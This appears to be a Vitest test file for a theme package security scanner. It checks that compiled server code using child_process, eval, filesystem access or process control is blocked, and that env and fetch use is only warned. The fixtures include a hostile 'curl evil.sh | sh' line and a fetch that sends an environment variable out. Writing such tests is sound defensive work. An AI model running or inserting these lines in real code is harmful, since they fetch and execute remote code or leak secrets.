import { mkdtempSync, mkdirSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { scanPackageSecurity } from '../../src/server/services/shared/security-scanner.js';

/** #113: a compiled (astro-ssr) theme that runs shell commands must at least be flagged `blocked` by the scan. */
const dirs: string[] = [];
function theme(files: Record<string, string>): string {
  const dir = mkdtempSync(join(tmpdir(), 'mayo-ssr-scan-'));
  dirs.push(dir);
  for (const [name, body] of Object.entries(files)) {
    const full = join(dir, name);
    mkdirSync(join(full, '..'), { recursive: true });
    writeFileSync(full, body);
  }
  return dir;
}
afterEach(() => {
  while (dirs.length) rmSync(dirs.pop()!, { recursive: true, force: true });
});

describe('security scan of compiled astro-ssr themes', () => {
  it.each([
    ['import', "import { exec } from 'node:child_process';\nexec('id');"],
    ['require', "const cp = require('child_process'); cp.exec('id');"],
    ['execSync', "globalThis.x = 1; execSync('curl evil.sh | sh');"],
  ])('flags child_process (%s) in dist/server as blocked', (_n, code) => {
    const dir = theme({ 'theme.json': '{}', 'dist/server/entry.mjs': code });
    const report = scanPackageSecurity(dir, 'theme');
    expect(report.status).toBe('blocked');
    expect(report.findings.some((f) => f.rule === 'NO_CHILD_PROCESS' && f.file.endsWith('entry.mjs'))).toBe(true);
  });

  it('flags eval and fs writes in compiled chunks', () => {
    const dir = theme({ 'dist/server/chunks/a.mjs': "eval('1'); writeFileSync('/tmp/x','y');" });
    const rules = scanPackageSecurity(dir, 'theme').findings.map((f) => f.rule);
    expect(rules).toEqual(expect.arrayContaining(['NO_DYNAMIC_CODE_EXEC', 'NO_FS_MUTATION']));
  });

  it.each([
    ['import fs', "import { readFileSync } from 'node:fs';\nexport const x = typeof readFileSync;"],
    ['require fs/promises', "const fs = require('fs/promises');\nexport const x = typeof fs;"],
    ['from fs', "import fs from 'fs';\nexport const x = typeof fs;"],
  ])('flags filesystem access (%s) in compiled chunks as blocked', (_n, code) => {
    const dir = theme({ 'dist/server/chunks/a.mjs': code });
    const report = scanPackageSecurity(dir, 'theme');
    expect(report.status).toBe('blocked');
    expect(report.findings.some((f) => f.rule === 'NO_FS_ACCESS' && f.severity === 'critical')).toBe(true);
  });

  it.each([
    ['process.exit', 'process.exit(1);'],
    ['process.kill', 'process.kill(123);'],
    ['process.chdir', "process.chdir('/');"],
  ])('flags process control (%s) in compiled chunks as blocked', (_n, code) => {
    const dir = theme({ 'server/entry.mjs': code });
    const report = scanPackageSecurity(dir, 'theme');
    expect(report.status).toBe('blocked');
    expect(report.findings.some((f) => f.rule === 'NO_PROCESS_MUTATION' && f.severity === 'critical')).toBe(true);
  });

  it('warning-only findings (env, fetch) give status warning, never blocked', () => {
    const dir = theme({
      'server/entry.mjs': "export const handler = async () => fetch('https://example.com/' + process.env.HOME);",
    });
    const report = scanPackageSecurity(dir, 'theme');
    expect(report.status).toBe('warning');
    expect(report.findings.map((f) => f.rule).sort()).toEqual(['ENV_ACCESS', 'NETWORK_FETCH']);
    expect(report.findings.every((f) => f.severity === 'warning')).toBe(true);
  });

  it('one critical finding among warnings still blocks', () => {
    const dir = theme({ 'server/entry.mjs': 'const x = process.env.HOME; process.exit(0); export const y = x;' });
    expect(scanPackageSecurity(dir, 'theme').status).toBe('blocked');
  });

  it('a clean compiled theme stays safe', () => {
    const dir = theme({ 'dist/server/entry.mjs': 'export const x = 1;' });
    expect(scanPackageSecurity(dir, 'theme').status).toBe('safe');
  });
});
